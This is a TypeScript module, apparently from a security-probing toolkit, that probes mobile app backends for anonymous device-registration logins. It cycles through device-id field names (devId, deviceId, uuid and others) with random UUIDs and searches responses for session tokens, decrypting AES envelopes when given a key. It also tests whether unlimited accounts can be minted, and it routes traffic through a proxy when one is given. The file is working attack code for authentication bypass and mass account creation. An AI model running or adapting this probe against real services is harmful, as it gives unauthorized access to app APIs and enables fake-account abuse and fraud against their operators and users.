import { randomUUID } from "node:crypto";
import { fetchUrl } from "../adapters/http.js";
import { writeArtifact } from "../adapters/artifacts.js";
import { unwrapEnvelopeBody } from "./envelopeBreak.js";

/** Anonymous device-registration login: many mobile backends hand out session
 *  tokens to a bare deviceId with no phone/email/captcha. Enumerates the
 *  device-id field name (devId/deviceId/uuid/…), finds the one the endpoint
 *  accepts, and proves whether unlimited accounts are mintable (second id on
 *  the winning field). A hit means the entire app API is reachable without
 *  owning a phone number. */

export interface DeviceLoginInput {
  readonly url: string;
  readonly outputRoot: string;
  /** Restrict probe bodies; {DEVICE} is substituted with a fresh id. When
   *  set, only this body shape is tried (field matrix skipped). */
  readonly bodyTemplate?: string;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  readonly headers?: Record<string, string>;
  /** AES envelope key; when set, {"data":"…"} responses are decrypted before
   *  the token hunt. */
  readonly cipherKey?: string;
}

export interface DeviceLoginTry {
  readonly field: string;
  readonly deviceId: string;
  readonly status: number;
  readonly accepted: boolean;
  readonly tokenField?: string;
  readonly tokenPrefix?: string;
  readonly evidence: string;
}

export interface DeviceLoginResult {
  readonly working: DeviceLoginTry[];
  readonly unlimited: boolean;
  readonly artifacts: { path: string; bytes: number }[];
}

const FIELDS = ["devId", "deviceId", "device_id", "uuid", "udid", "did"];
const TOKEN_KEYS = new Set(["token", "accessToken", "access_token", "sessionToken", "sessionId", "jwt", "webToken"]);
/** Keys that merely TALK about a token (error / refresh / expiry) are not a session. */
const TOKEN_NEGATIVE = /invalid|error|expired|expir|refresh|revoke|blacklist/i;

const findToken = (body: string): { field: string; prefix: string } | null => {
  try {
    const walk = (o: unknown): { field: string; prefix: string } | null => {
      if (!o || typeof o !== "object") return null;
      if (Array.isArray(o)) { for (const x of o) { const r = walk(x); if (r) return r; } return null; }
      for (const [k, v] of Object.entries(o as Record<string, unknown>)) {
        if (typeof v === "string" && v.length > 20 && !TOKEN_NEGATIVE.test(k) && (TOKEN_KEYS.has(k) || /token/i.test(k))) return { field: k, prefix: v.slice(0, 16) };
        const nested = walk(v);
        if (nested) return nested;
      }
      return null;
    };
    return walk(JSON.parse(body));
  } catch { return null; }
};

const post = (input: DeviceLoginInput, body: string, json: boolean): ReturnType<typeof fetchUrl> => fetchUrl(input.url, {
  method: "POST", body,
  headers: { "content-type": json ? "application/json" : "application/x-www-form-urlencoded", ...(input.headers ?? {}) },
  maxAttempts: 1, redirect: "manual", proxy: input.proxy, timeoutMs: input.timeoutMs ?? 12_000, maxBytes: 512 * 1024,
});

export const probeDeviceLogin = async (input: DeviceLoginInput): Promise<DeviceLoginResult> => {
  const working: DeviceLoginTry[] = [];
  const tries: DeviceLoginTry[] = [];
  // `attempt` mints the id itself and records the SAME id it put on the wire,
  // so the artifact's deviceId is the one the server actually saw.
  const attempt = async (field: string, makeBody: (id: string) => string, json: boolean): Promise<DeviceLoginTry> => {
    const id = randomUUID();
    const r = await post(input, makeBody(id), json);
    const tok = findToken(unwrapEnvelopeBody(r.body, input.cipherKey));
    const accepted = r.status >= 200 && r.status < 300 && tok !== null;
    const evidence = tok ? `token field "${tok.field}" (${tok.prefix}…)` : `${r.status} ${r.body.slice(0, 60)}`;
    return { field, deviceId: id, status: r.status, accepted, tokenField: tok?.field, tokenPrefix: tok?.prefix, evidence };
  };

  const templated = input.bodyTemplate !== undefined;
  const makeBody = (field: string) => (id: string): string => templated
    ? input.bodyTemplate!.replaceAll("{DEVICE}", id)
    : JSON.stringify({ [field]: id });
  const fields = templated ? ["template"] : FIELDS;
  for (const field of fields) {
    const row = await attempt(field, makeBody(field), templated ? input.bodyTemplate!.trim().startsWith("{") : true);
    tries.push(row);
    if (row.accepted) working.push(row);
  }

  // Second, independent id on the winning field proves unlimited minting.
  let unlimited = false;
  const win = working[0];
  if (win) {
    const body = makeBody(win.field)(randomUUID());
    const r2 = await post(input, body, body.trim().startsWith("{"));
    unlimited = r2.status >= 200 && r2.status < 300 && findToken(unwrapEnvelopeBody(r2.body, input.cipherKey)) !== null;
  }
  const doc = JSON.stringify({ url: input.url, tries, working, unlimited }, null, 2);
  const artifact = await writeArtifact(input.outputRoot, "device_login.json", doc);
  return { working, unlimited, artifacts: [artifact] };
};
